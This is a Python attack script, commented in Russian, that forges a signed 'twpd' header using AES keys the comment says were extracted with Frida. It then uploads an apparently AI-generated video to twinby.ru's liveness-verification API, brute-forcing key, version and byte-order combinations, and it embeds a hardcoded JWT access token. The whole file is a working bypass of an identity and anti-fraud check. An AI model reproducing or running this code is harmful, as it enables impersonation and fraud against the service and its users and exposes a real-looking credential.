import os, time, struct, uuid, requests, base64
from Crypto.Cipher import AES

JWT_TOKEN = "eyJhbGciOiJFUzI1NiIsImtpZCI6InQwaFVEaGgwbFYxK285SWhiaTJoQlZ1QnEzeUF6aURRR3RnRnJCdlVWbnMiLCJ0eXAiOiJKV1QifQ.eyJpc3MiOiJhdXRoLXNydiIsInN1YiI6IjEyMzEyMzU5Mzg5NTA1NDU0MDkiLCJleHAiOjE3OTU4MzE3ODksImlhdCI6MTc5NTgxMzcyOSwianRpIjoiYzFlY2YyNTItZDZlZi00M2U2LWEwOWUtZjBmZTlmMjM3MjdkIiwidmVyc2lvbiI6MywidHlwZSI6ImFjY2VzcyIsInNlc3Npb25faWQiOiJjNzE2NWUwMS1iYmQ2LTRjMzctODkzZS1jMzI4OTNjNjEwYzUiLCJjbGllbnRfaWQiOiIiLCJyb2xlIjp7ImlzX3N0YWZmIjpmYWxzZSwiaXNfYWRtaW4iOmZhbHNlfSwidXNlcl9pZCI6MTIzMTIzNTkzODk1MDU0NTQwOSwidXVpZCI6IjY4ODMyOTkzLWIwZWItNDUwNC04N2Q1LWFhMGZiMGZhMDQxZCIsInRlbmFudF9pZCI6IkNJUyJ9.qDGiLYlTpkaO1P1xmQqowXC6d6yekut9Vr0j7sgkj_wGmVVw9xoiv2hSiJ3Y-l8l7HYDSjf3nv3NWZXpt5O1Tw"
VIDEO_FILE = "grok-video-2a8a2b9f-6a6d-4ee1-9c82-7d9f3e5ed7c9.mp4"
API_URL = "https://twinby.ru/api/photo/liveness/v2"

# Ключи, которые мы поймали в Frida
KEYS = [
    "239efa9b23f8e3372f91741687a22c33",
    "2fecf12590caaa5bbc2af720a537278c",
    "7a99a5f6090cd506e518d15f2757b0c3",
    "365b59e01ec684d0d51fcbdff769a8d9",
    "eaa09abd0ff36cd97c16c3300ad66abb",
]

def generate_twpd(key_hex, ts, version, endian):
    key = bytes.fromhex(key_hex)
    if endian == "big":
        plaintext = struct.pack(">Q", ts) + bytes([version])
    else:
        plaintext = struct.pack("<Q", ts) + bytes([version])
    
    iv = os.urandom(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
    ct, tag = cipher.encrypt_and_digest(plaintext)
    return (iv + ct + tag).hex()

def main():
    if not os.path.exists(VIDEO_FILE):
        print(f"[-] Файл {VIDEO_FILE} не найден!")
        return

    with open(VIDEO_FILE, "rb") as f:
        video_data = f.read()

    ts = int(time.time() * 1000)
    
    # Перебираем ключи, версии, порядок байт
    for key in KEYS:
        for version in [1, 0, 2]:
            for endian in ["big", "little"]:
                twpd = generate_twpd(key, ts, version, endian)
                
                boundary = f"----WebKitFormBoundary{uuid.uuid4().hex}"
                body = (
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="data"; filename="REC{time.time_ns()}.mp4"\r\n'
                    f"Content-Type: video/mp4\r\n\r\n"
                ).encode() + video_data + f"\r\n--{boundary}--\r\n".encode()

                headers = {
                    "User-Agent": "Dart/3.11 (dart:io)",
                    "Authorization": f"JWT {JWT_TOKEN}",
                    "Content-Type": f"multipart/form-data; boundary={boundary}",
                    "twpd": twpd,
                }

                print(f"[*] Пробуем ключ={key[:8]}... версия={version} endian={endian}")
                try:
                    resp = requests.post(API_URL, headers=headers, data=body, timeout=10)
                    print(f"    -> Статус: {resp.status_code}, Ответ: {resp.text[:100]}")
                    
                    if resp.status_code != 422:
                        print(f"\n[✅] УСПЕХ! Ключ={key}, версия={version}, endian={endian}")
                        print(f"    TWPD: {twpd}")
                        return
                except Exception as e:
                    print(f"    -> Ошибка: {e}")

    print("\n[❌] Все комбинации вернули 422. Значит, проблема не в ключе/формате, а в чем-то другом.")

if __name__ == "__main__":
    main()